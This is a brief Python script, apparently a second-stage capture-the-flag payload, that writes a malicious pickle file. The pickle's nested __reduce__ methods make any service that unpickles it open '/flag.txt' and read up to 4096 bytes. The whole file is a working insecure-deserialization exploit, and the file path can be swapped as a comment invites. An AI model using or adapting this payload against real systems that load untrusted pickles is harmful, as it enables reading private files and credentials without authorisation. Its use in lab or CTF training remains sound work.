# payload2.py
import pickle, os

FLAG_PATH = "/flag.txt"  # replace with whatever Step 1 revealed


class OpenFD:
    def __reduce__(self):
        return (os.open, (FLAG_PATH, 0))  # 0 == os.O_RDONLY


class ReadFlag:
    def __reduce__(self):
        return (os.read, (OpenFD(), 4096))


with open("payload2.bin", "wb") as f:
    pickle.dump(ReadFlag(), f)
